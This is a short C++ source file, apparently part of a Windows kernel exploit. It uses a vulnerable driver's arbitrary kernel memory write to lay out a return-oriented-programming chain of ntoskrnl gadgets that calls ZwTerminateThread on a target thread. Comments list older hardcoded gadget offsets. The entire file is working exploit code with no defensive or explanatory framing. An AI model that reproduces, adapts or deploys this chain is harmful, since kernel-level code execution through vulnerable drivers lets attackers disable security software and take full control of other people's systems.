#include "ropchains.h"

void ropreturn(VulnerableDriver& driver, UINT64 ntobase, UINT64 targetret, UINT64 threadhandle, const kerneloffsets& offsets) {
	UINT64 zero = 0;
	UINT64 zwtermthread = ntobase + offsets.ZwTerminateThreadOffset; //old val was 6a64a0
	//start here, we overwrite return part LAST. 
	
	driver.Write(targetret+0x8, threadhandle); //thread handle

	driver.Write(targetret+0x10, ntobase + offsets.GADGET_pop_rdx_ret); //pop rdx ret old: 0x2eb647
	driver.Write(targetret + 0x18, zero); //pop rdx ret

	driver.Write(targetret+0x20, ntobase + offsets.GADGET_pop_rax_ret); //pop rax ret old: 0x6e7de4
	driver.Write(targetret + 0x28, zwtermthread); //

	driver.Write(targetret + 0x30, ntobase + offsets.GADGET_ret); //ret old:  0x6f290c
	
	driver.Write(targetret + 0x38, ntobase + offsets.GADGET_jmp_rax); //jmp rax old: 0x204816


	//this should work
	driver.Write(targetret, ntobase + offsets.GADGET_pop_rcx_ret); //pop rcx ret old: 0x258f5a
}